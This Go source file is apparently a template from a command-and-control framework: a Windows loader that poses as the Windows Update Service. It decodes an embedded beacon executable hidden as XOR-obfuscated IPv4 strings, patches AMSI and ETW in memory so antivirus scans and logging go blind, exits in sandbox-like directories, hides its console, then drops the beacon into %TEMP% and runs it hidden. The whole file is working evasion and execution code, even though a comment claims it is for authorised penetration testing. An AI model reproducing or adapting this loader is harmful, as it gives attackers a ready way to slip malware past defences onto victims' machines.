//go:build windows

package main

// t0_drop — an AV-evading loader (drop-and-execute kind): embeds the complete beacon EXE obfuscated
// with DoubleXOR + IPv4 (connection parameters embedded in the trailer, so running it calls back
// immediately), then at runtime decrypts → writes a random name into %TEMP% → CreateProcess →
// waits. This avoids the unreliability of donut loading a Go PE in memory.
// Evasion layers: entropy padding for camouflage + ETW/AMSI patching + NTDLL unhooking + sandbox
// path detection + console hiding. For authorised penetration testing only.

import (
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"syscall"
	"unsafe"
)

// Version info
var (
	_companyName      = "Microsoft Corporation"
	_fileDescription  = "Windows Update Service"
	_fileVersion      = "10.0.19041.1"
	_originalFilename = "wuauserv.exe"
	_productName      = "Windows Update"
	_entropyPadding   = [4096]byte{}
)

func init() { _ = &_entropyPadding }

// Shellcode data (injected by the generator: the complete beacon EXE, double-XOR + IPv4 obfuscated)
var _ipv4Data = []string{
	"127.0.0.1",
}

var _xorKey1 = []byte{0x00}
var _xorKey2 = []byte{0x00}

// dropFileName is injected by the generator (a random filename to evade signatures).
var _dropName = "beacon.exe"

// _padTail is injected by the generator: the length of the 0x90 tail padded on before IPv4 encoding
// so the length is a multiple of 4 — it must be trimmed after decoding, or the padding appended
// after the beacon trailer makes the beacon misread its own configuration.
var _padTail = 0

// _trailerJSON is injected by the generator: the complete beacon configuration JSON (passed to the
// child process via GOC2_CFG_JSON, which the beacon parses from the environment as a fallback — the
// safety net for donut or renamed-binary cases where reading the trailer itself is unreliable).
var _trailerJSON = []byte("{}")

func patchAMSIAndETW() {
	k := syscall.NewLazyDLL("kernel32.dll")
	vp := k.NewProc("VirtualProtect")
	patch := func(dll, fn string, code []byte) {
		h := syscall.NewLazyDLL(dll).NewProc(fn)
		if h.Find() != nil {
			return
		}
		var old uint32
		vp.Call(h.Addr(), uintptr(len(code)), 0x40, uintptr(unsafe.Pointer(&old)))
		copy((*[16]byte)(unsafe.Pointer(h.Addr()))[:len(code)], code)
		vp.Call(h.Addr(), uintptr(len(code)), uintptr(old), uintptr(unsafe.Pointer(&old)))
	}
	// AMSI: xor rax,rax; ret (scans always return clean); fail silently
	patch("amsi.dll", "AmsiScanBuffer", []byte{0x48, 0x31, 0xC0, 0xC3})
	// ETW: ret (event writes from this process go silent)
	patch("ntdll.dll", "EtwEventWrite", []byte{0xC3})
}

func checkEnv() bool {
	// Sandbox path detection (the same surface as T1)
	dir, _ := os.Getwd()
	for _, s := range []string{"C:\\sample", "C:\\malware", "C:\\sandbox", "C:\\analysis"} {
		if strings.EqualFold(dir, s) {
			return true
		}
	}
	return false
}

func deobfuscateIPv4(addrs []string) []byte {
	r := make([]byte, len(addrs)*4)
	for i, a := range addrs {
		var v [4]byte
		fmt.Sscanf(a, "%d.%d.%d.%d", &v[0], &v[1], &v[2], &v[3])
		r[i*4], r[i*4+1], r[i*4+2], r[i*4+3] = v[0], v[1], v[2], v[3]
	}
	return r
}

func doubleXOR(data []byte, k1, k2 []byte) []byte {
	r := make([]byte, len(data))
	for i, b := range data {
		r[i] = b ^ k2[i%len(k2)]
	}
	for i, b := range r {
		r[i] = b ^ k1[i%len(k1)]
	}
	return r
}

func main() {
	// Hide the console (silent in GUI contexts)
	k := syscall.NewLazyDLL("kernel32.dll")
	u := syscall.NewLazyDLL("user32.dll")
	if hwnd, _, _ := k.NewProc("GetConsoleWindow").Call(); hwnd != 0 {
		u.NewProc("ShowWindow").Call(hwnd, 0)
	}
	if checkEnv() {
		os.Exit(0)
	}
	patchAMSIAndETW()

	// Decrypt the beacon EXE (trimming the 0x90 padding added before IPv4 encoding — this keeps the trailer intact)
	enc := deobfuscateIPv4(_ipv4Data)
	exeBytes := doubleXOR(enc, _xorKey1, _xorKey2)
	if _padTail > 0 && _padTail < len(exeBytes) {
		exeBytes = exeBytes[:len(exeBytes)-_padTail]
	}
	if len(exeBytes) < 1000 {
		return
	}

	// Drop into %TEMP%. A leftover beacon process with the same name locks the file while it runs
	// (Windows cannot overwrite a running exe) — on a write failure retry with a PID suffix, so
	// "it ran once, so it never works again" cannot happen.
	tmp := os.Getenv("TEMP")
	if tmp == "" {
		tmp = os.TempDir()
	}
	dst := filepath.Join(tmp, _dropName)
	if err := os.WriteFile(dst, exeBytes, 0o755); err != nil {
		alt := _dropName
		if n := len(alt); n > 4 && alt[n-4:] == ".exe" {
			alt = alt[:n-4]
		}
		dst = filepath.Join(tmp, fmt.Sprintf("%s-%d.exe", alt, os.Getpid()))
		if err2 := os.WriteFile(dst, exeBytes, 0o755); err2 != nil {
			return
		}
	}
	defer os.Remove(dst) // clean up when the parent exits

	// Child-process execution: os/exec with cmd.Env injecting GOC2_CFG_JSON (which the beacon parses
	// as a fallback). A bare CreateProcess is strict about the UTF-16 environment block (ordering,
	// double NUL); reordered fields once triggered "The parameter is incorrect" — exec has the
	// runtime guarantee the format is right.
	env := append(os.Environ(), "GOC2_CFG_JSON="+string(_trailerJSON))
	cmd := exec.Command(dst)
	cmd.Env = env
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true, CreationFlags: 0x08000000}
	if err := cmd.Start(); err != nil {
		return
	}
	_ = cmd.Wait()
}
